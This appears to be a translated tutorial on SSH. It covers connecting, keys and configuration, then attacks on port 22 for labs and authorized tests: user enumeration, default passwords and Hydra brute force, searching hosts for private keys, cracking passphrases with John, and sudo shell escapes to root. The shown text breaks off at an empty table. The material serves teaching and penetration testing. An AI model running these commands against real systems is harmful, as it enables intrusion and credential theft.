---
title: "SSH Guide: Commands, Keys, Port 22 Attacks and Defenses"
description: "SSH explained: how to connect, create keys and open tunnels, then enumeration, brute force and key theft on port 22, plus the defenses you should enable."
image: /ssh.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - openssh
  - ssh-tunneling
featured: true
slug: ssh
keyword: ssh
ai_label: translated
---
**SSH is the protocol that lets you run a computer remotely over an encrypted connection, usually on TCP port 22.** Here you'll find the commands to use it on Linux, macOS, and Windows, then the techniques to attack it in labs, CTFs, and authorized tests, and the settings that stop them.

## What is SSH and how does it work

What is SSH? It stands for **Secure Shell**, and it gives you the terminal of another machine as if you were sitting in front of it. It replaced Telnet, which sends everything in clear text, passwords included. Today it also copies files, publishes code to GitHub, and carries other services inside an encrypted channel.

On the other end there's a program listening, `sshd`, usually on TCP port 22. Every connection goes through the same steps, in this order:

![The SSH connection: first the encrypted channel, then proof of who you are](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDU2MiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtZb3VyIFBDIHwgU1NIIHNlcnZlciZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBPcGVucyB0aGUgY29ubmVjdGlvbiBvbiBwb3J0IDIyJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFN0YXRlcyBpdHMgdmVyc2lvbiwgaW4gY2xlYXIgdGV4dCZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBTaG93cyBpdHMgcHVibGljIGtleSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBBZ3JlZXMgb24ga2V5cyBhbmQgZW5jcnlwdHMgdGhlIGNoYW5uZWwmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgUHJvdmVzIHdobyB5b3UgYXJlIHdpdGggYSBwYXNzd29yZCBvciBrZXkmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgT3BlbnMgdGhlIHRlcm1pbmFsJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjU2MiIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjU1MCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjU1MCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjExMC42NDYiIHk9Ijg5IiB3aWR0aD0iMzM4LjcwOCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gT3BlbnMgdGhlIGNvbm5lY3Rpb24gb24gcG9ydCAyMjwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMTM4IiB4Mj0iNDEwIiB5Mj0iMTM4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxMTQuODgzIiB5PSIxNjIiIHdpZHRoPSIzMzAuMjM0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBTdGF0ZXMgaXRzIHZlcnNpb24sIGluIGNsZWFyIHRleHQ8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjIxMSIgeDI9IjE1MCIgeTI9IjIxMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTYyLjA3IiB5PSIyMzUiIHdpZHRoPSIyMzUuODYiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIFNob3dzIGl0cyBwdWJsaWMga2V5PC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIyODQiIHgyPSIxNTAiIHkyPSIyODQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjY3LjUwMzQiIHk9IjMwOCIgd2lkdGg9IjQyNC45OTMiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIEFncmVlcyBvbiBrZXlzIGFuZCBlbmNyeXB0cyB0aGUgY2hhbm5lbDwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMzU3IiB4Mj0iNDEwIiB5Mj0iMzU3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI2OS42MjIiIHk9IjM4MSIgd2lkdGg9IjQyMC43NTYiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0MDMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjUuIFByb3ZlcyB3aG8geW91IGFyZSB3aXRoIGEgcGFzc3dvcmQgb3I8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI0MjYiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPmtleTwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iNDUzIiB4Mj0iNDEwIiB5Mj0iNDUzIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNzAuMzUyIiB5PSI0NzciIHdpZHRoPSIyMTkuMjk2IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNDk5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj42LiBPcGVucyB0aGUgdGVybWluYWw8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjUyNiIgeDI9IjE1MCIgeTI9IjUyNiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxNDYiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPllvdXIgUEM8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5TU0ggc2VydmVyPC90ZXh0Pgo8L3N2Zz4K)

Two steps matter to an attacker. The version travels before encryption, so anyone can read it. And encryption doesn't help if the password is weak or the key has ended up in the wrong hands: almost all the attacks below start from there.

### SSH, Telnet, SFTP, TLS, and VPN: what's the difference?

They often get mentioned together, but they do different jobs:

| Name | What it's for | Difference from SSH |
| --- | --- | --- |
| Telnet | Remote terminal, port 23 | Sends everything in clear text. If you find it on, turn it off |
| SFTP | Copying files | Runs inside SSH: same port and same credentials |
| TLS (the old SSL) and HTTPS | Encrypting websites and apps, usually on port 443 | Protects a program's traffic, doesn't give you a terminal |
| VPN | Connecting your device to an entire network | SSH takes you to one machine, or to a port through a tunnel |
| RDP | Windows remote desktop, port 3389 | Shows the screen, SSH only the text |

## How to connect with SSH from Linux, macOS, and Windows

The SSH command is the same everywhere. Open a terminal (on Windows, Command Prompt or PowerShell works) and type the username, an @ sign, and the address:

```bash
ssh user@server

# Server on another port
ssh -p 2222 user@server

# Runs a single command and exits
ssh user@server id
```

The first time, the client says it doesn't know the server and shows its fingerprint (a code that identifies the machine's key). Compare it with the one the server's admin gives you, then type `yes`. If `REMOTE HOST IDENTIFICATION HAS CHANGED` appears someday, the key has changed: either the server was reinstalled or someone is in the middle. Check before you remove the old entry with `ssh-keygen -R <host>`.

### How to enable SSH on Ubuntu

To log into an Ubuntu machine, the SSH server has to be running on it:

```bash
sudo apt install openssh-server

# Check the configuration before every restart
sudo sshd -t
sudo systemctl restart ssh.service
```

`sshd -t` checks the configuration: if it prints nothing, it's written correctly. Always do this before a restart, because with a mistake the server may not come back up, and if SSH is your only way in, you're locked out. The configuration lives in `/etc/ssh/sshd_config` and in the files inside `/etc/ssh/sshd_config.d/`.

### Enable SSH on Windows

Windows already includes the OpenSSH client and server. On Windows Server 2025 the server is installed and just needs starting; on other versions, first add the **OpenSSH Server** feature. From PowerShell as administrator:

```powershell
Start-Service sshd
Set-Service -Name sshd -StartupType 'Automatic'
```

The second line makes it start at every boot. To manage Windows without SSH there's also WinRM on port 5985.

### SSH on Raspberry Pi

On Raspberry Pi OS the SSH server has to be turned on. The easiest time is before the first boot: in **Raspberry Pi Imager**, turn on SSH in the remote access section, together with username and password. If the system is already running, use `sudo raspi-config` and look for SSH among the interfaces, or create an empty file and reboot:

```bash
sudo touch /boot/firmware/ssh
sudo reboot
```

From another computer on the same network:

```bash
ssh <USER>@raspberrypi.local
```

If that name doesn't respond, use the IP address you find in your router. Never keep the old pair `pi` and `raspberry`: it's the first one bots try, and also the first one to check in a test.

### SSH on Mac, iPhone, and iPad

On a Mac the client is already there: open **Terminal** and type `ssh user@server`. To log *into* the Mac you have to turn on the server: **System Settings**, **General**, **Sharing**, then **Remote Login**. In the same window choose which users can log in, and read the ready-made command. Keep only the ones you need.

On iPhone and iPad you need an app with an SSH client. Pick one that stores keys on the device and protects them with your passcode or face, because that's where your server access lives.

## How to generate an SSH key with ssh-keygen

To generate an SSH key, you create a pair of files: the **private** one stays on your computer, and the **public** one (the one ending in `.pub`) gets copied to the server. Normally whoever holds the private key gets in without knowing the account password.

```bash
# Creates the pair
ssh-keygen -t ed25519

# Copies the public key to the server
ssh-copy-id user@server
```

Choose `ed25519`: it's short and fast. RSA at 4096 bits is only for old systems that don't support it. When `ssh-keygen` asks for a passphrase (a password that protects the file), set one: if someone steals the file, they still have to guess it. `ssh-copy-id` adds the public key to `~/.ssh/authorized_keys` on the server, the list of keys allowed to log in.

For GitHub the pair is the same: paste the contents of `id_ed25519.pub` into your account settings, then test it:

```bash
ssh -T git@github.com
```

If it greets you with your username, it works. It also says it doesn't offer a shell, and that's normal.

### SSH keys on Windows: ssh-keygen, PuTTY, and PuTTYgen

On Windows the short route is PowerShell: `ssh-keygen` is already there. Only `ssh-copy-id` is missing, so copy the public key like this:

```powershell
ssh-keygen -t ed25519
type $env:USERPROFILE\.ssh\id_ed25519.pub | ssh user@server "cat >> .ssh/authorized_keys"
```

If the server is another Windows machine and the user is an administrator, the key goes into `C:\ProgramData\ssh\administrators_authorized_keys` instead. It's a common reason why “the key is right but it won't let me in.”

**PuTTY** is an SSH client with a graphical interface. **PuTTYgen** is the program that creates its keys, in a format of its own, with the `.ppk` extension. OpenSSH can't read it, so sometimes you have to convert. In PuTTYgen load the file and export it in OpenSSH format from the **Conversions** menu. On Linux one command is enough:

```bash
# From PuTTY to OpenSSH
puttygen key.ppk -O private-openssh -o id_key

# From OpenSSH to PuTTY
puttygen id_key -o key.ppk
```

It's useful in tests too: a `.ppk` file found in a shared folder is a private key like any other.

### The SSH config file, so you don't retype everything

If you manage many servers, the `~/.ssh/config` file is worth setting up. With these lines you just type `ssh web`:

```text
Host web
    HostName 10.10.10.10
    User admin
    Port 2222
    IdentityFile ~/.ssh/id_ed25519
```

For an authorized test, this is one of the first files to read on a compromised machine: it shows where the user can go and with which key.

### GitHub SSH key and GitLab SSH key

A GitHub SSH key lets you download and upload code without typing your password every time. Create the pair, have the agent (the program that remembers open keys) hold it, and show the public part:

```bash
ssh-keygen -t ed25519 -C "you@example.com"

eval "$(ssh-agent -s)"
ssh-add ~/.ssh/id_ed25519

cat ~/.ssh/id_ed25519.pub
```

Copy the whole line and paste it into your account:

- **GitHub**: profile photo, **Settings**, **SSH and GPG keys**, **New SSH key**.
- **GitLab**: avatar, **Edit profile**, **Access**, **SSH keys**, **Add new key**.

Then test the connection:

```bash
ssh -T git@github.com
ssh -T git@gitlab.com
```

If the network you're on blocks port 22, GitHub also answers on 443. Add these lines to `~/.ssh/config`:

```text
Host github.com
    Hostname ssh.github.com
    Port 443
    User git
```

In a penetration test it works the other way round: a key found on a server may open the company's repositories. `ssh -T` with that key tells you which account it belongs to, before you download anything.

## Enumeration: what port 22 tells you

Enumeration (gathering information before attacking) starts from the banner, the line the server introduces itself with. The tests with `127.0.0.1` on this page come from one of our lab servers, OpenSSH 9.6p1 on Ubuntu, listening on port 2222.

```bash
nc -vn 127.0.0.1 2222
```

```text
SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20
```

Here you read the program, its version, and the system. Pay attention to the final part: Ubuntu and Debian fix vulnerabilities without changing the OpenSSH version number. A “9.6p1” may already be patched, so compare the full package version with the distribution's advisories before writing “vulnerable” in a report.

Then ask the server what it accepts. The same checks can be done with [Nmap](/en/articles/nmap/) and ssh-audit:

```bash
# Server version and keys
nmap -sV -sC -p 22 <IP>

# Is SSH hidden on another port?
nmap -p- --open <IP>

# Login methods for a user
nmap -p 22 --script ssh-auth-methods --script-args="ssh.user=root" <IP>

# Algorithms: plain list first, then the rated one
nmap -p 22 --script ssh2-enum-algos <IP>
ssh-audit <IP>

# Server public key
ssh-keyscan -t ed25519 <IP>
```

The answer that decides the next step is the one from `ssh-auth-methods`:

```text
| ssh-auth-methods:
|   Supported authentication methods:
|     publickey
|     password
|_    keyboard-interactive
```

- **If `password` is there**: it makes sense to try credentials.
- **If only `publickey` is there**: brute force is pointless: you have to find a key.
- **If `keyboard-interactive` is there**: it may be a normal password or a second factor. You find out by trying to log in.

If `ssh-keyscan` returns the same key on two addresses, you're looking at the same machine or two copies of the same disk. The old algorithms flagged by `ssh-audit` go in the report, but on their own they don't get anyone in.

### Finding valid users (CVE-2018-15473)

Up to and including version 7.7, OpenSSH responds differently to a malformed request if the user exists. With a list of names you get the real ones, without knowing any password. Metasploit has the module ready:

```text
msfconsole -q
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS 10.10.10.10
set USER_FILE /usr/share/metasploit-framework/data/wordlists/unix_users.txt
run
```

First put a made-up name in the list: if the module says that one exists too, the result isn't valid. On patched versions, look for names elsewhere: website, email, document metadata.

## Default credentials and password brute force

You need a server that accepts `password`. Before brute force (trying passwords one after another), try the factory ones: a few attempts are enough, and they don't leave a trail of errors.

| System | User | Password |
| --- | --- | --- |
| Raspberry Pi (old images) | `pi` | `raspberry` |
| Cisco | `cisco` | `cisco` |
| Linux test machines | `root` | `root`, `toor` |

If that fails, move on to a wordlist. Hydra is the common choice, and Medusa does the same job:

```bash
# One user, many passwords
hydra -l admin -P passwords.txt -t 4 ssh://<IP>

# The same with Medusa
medusa -h <IP> -u admin -P passwords.txt -M ssh -t 4

# Alternatives
ncrack -p 22 --user root -P passwords.txt <IP>
legba ssh --username admin --password passwords.txt --target <IP>:22
```

Against the lab, with a list of three passwords, Hydra responds like this:

```text
[2222][ssh] host: 127.0.0.1   login: lab   password: sunshine
1 of 1 target successfully completed, 1 valid password found
```

Stay within `-t 4`: with too many attempts at once, many servers drop connections, and you miss valid passwords without noticing. With one password and many users (`-L users.txt -p`) it's called password spraying, which doesn't lock individual accounts.

Recent OpenSSH versions also have an automatic brake, **PerSourcePenalties**: for a while, they refuse any address that fails too often, without any configuration. The 9.6 in our lab doesn't have it yet. If the server suddenly stops answering only you, the reason is often this, or fail2ban.

### The same password on other machines

Try any credential you find on the rest of the network in scope: admins often reuse the same one.

```bash
crackmapexec ssh <SUBNET> -u admin -p <PASSWORD> --continue-on-success
```

A `[+]` marks where it works. CrackMapExec is no longer developed: its successor is NetExec, and the command starts with `netexec`. Old Unix machines can trust each other even without a password, with rlogin on port 513.

## Stolen private keys: find them, open them, use them

When the server only accepts keys, you look for a key. You find them in personal folders, backups, Git repositories, and open shares, for example an FTP server with anonymous access. If you already have a shell on the machine:

```bash
find / -name authorized_keys 2>/dev/null
find / -name "id_*" 2>/dev/null

# Files with any name that contain a private key
grep -lr "PRIVATE KEY" /home /root /opt /var 2>/dev/null
```

SSH-KeyHunter automates this search. With the key in hand, check whether it's protected, then use it:

```bash
chmod 600 id_rsa

# Prints the public key only if there is no passphrase
ssh-keygen -y -P '' -f id_rsa

ssh -i id_rsa user@server
```

`ssh-keygen -y` prints the public key when the private one is unprotected; otherwise it replies `incorrect passphrase supplied`. At the end of the public key there's often a comment with a name and a machine: a good hint about which username to try. Without `chmod 600` the client ignores the key, because other users could read it:

```text
Permissions 0644 for 'id_lab' are too open.
This private key will be ignored.
```

If there's a passphrase, you try to guess it on your own computer, without touching the server:

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

`ssh2john` turns the key into a hash (a fingerprint from which you can only try to recover the password), and John compares it with the list. With a long, random passphrase you'll never crack it, and nothing shows up in any server log.

### From key to root: a complete chain

In CTFs port 22 is almost always the second step, not the first:

![A typical CTF chain: the key is found elsewhere, SSH opens the door, sudo gets root](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDYyMyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90OyEgQW5vbnltb3VzIEZUUCB8IEEgcHJpdmF0ZSBrZXkgc2l0cyBpbiB0aGUgYmFja3VwcyZxdW90OywgJnF1b3Q7ISBQYXNzcGhyYXNlIHwgSm9obiBmaW5kcyBpdCB3aXRoIGEgd29yZCBsaXN0JnF1b3Q7LCAmcXVvdDshIFNTSCBhY2Nlc3MgfCBUaGUga2V5IG9wZW5zIHRoZSBzZXNzaW9uIG9mIGEgbm9ybWFsIHVzZXImcXVvdDssICZxdW90OyEgTWlzY29uZmlndXJlZCBzdWRvIHwgQSBoYXJtbGVzcyBwcm9ncmFtIHJ1bnMgYXMgcm9vdCZxdW90OywgJnF1b3Q7ISBSb290IHwgVGhhdCBwcm9ncmFtIG9wZW5zIGEgc2hlbGwmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNjIzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI0IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjYyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBBbm9ueW1vdXMgRlRQPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODgiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPkEgcHJpdmF0ZSBrZXkgc2l0cyBpbiB0aGUgYmFja3VwczwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMTA3IiB4Mj0iMjgwIiB5Mj0iMTQ1IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyNCIgeT0iMTQ3IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+Mi4gUGFzc3BocmFzZTwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjIxMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+Sm9obiBmaW5kcyBpdCB3aXRoIGEgd29yZCBsaXN0PC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIyMzAiIHgyPSIyODAiIHkyPSIyNjgiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSIyNzAiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzA4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4zLiBTU0ggYWNjZXNzPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMzM0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5UaGUga2V5IG9wZW5zIHRoZSBzZXNzaW9uIG9mIGEgbm9ybWFsIHVzZXI8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjM1MyIgeDI9IjI4MCIgeTI9IjM5MSIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjM5MyIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0MzEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjQuIE1pc2NvbmZpZ3VyZWQgc3VkbzwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjQ1NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+QSBoYXJtbGVzcyBwcm9ncmFtIHJ1bnMgYXMgcm9vdDwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iNDc2IiB4Mj0iMjgwIiB5Mj0iNTE0IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyNCIgeT0iNTE2IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU1NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+NS4gUm9vdDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjU4MCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+VGhhdCBwcm9ncmFtIG9wZW5zIGEgc2hlbGw8L3RleHQ+Cjwvc3ZnPgo=)

As soon as you're in, ask sudo what you can run:

```bash
sudo -l

# If vim is allowed without a password
sudo vim -c ':!/bin/bash'

# If find is allowed without a password
sudo find /etc/passwd -exec /bin/bash \;
```

Both `vim` and `find` can launch other programs. If sudo runs them as root, the shell they open is root too: `id` should reply `uid=0(root)`.

### Weak keys and certificates

An OpenSSL bug on Debian (CVE-2008-0166) produced predictable keys: there are few of them, and they're collected in public archives. If you find one in an old `authorized_keys`, the matching private key is already downloadable. It affects very old systems and appliances that were never updated.

Some companies use **SSH certificates** instead: a key signed by an internal authority, valid for certain users. If you find one, read who it applies to:

```bash
ssh-keygen -L -f user_key-cert.pub
ssh -o CertificateFile=user_key-cert.pub -i user_key user@server
```

The `Principals` field lists the users you can log in as, and `Valid` gives the expiry. Whoever steals the authority's key can sign a certificate for anyone.

## SSH vulnerabilities to check

The flaws that let you in without credentials are rare. Recognize them by version and program, because “SSH” isn't only OpenSSH:

| Flaw | Who it affects | What it allows |
| --- | --- | --- |
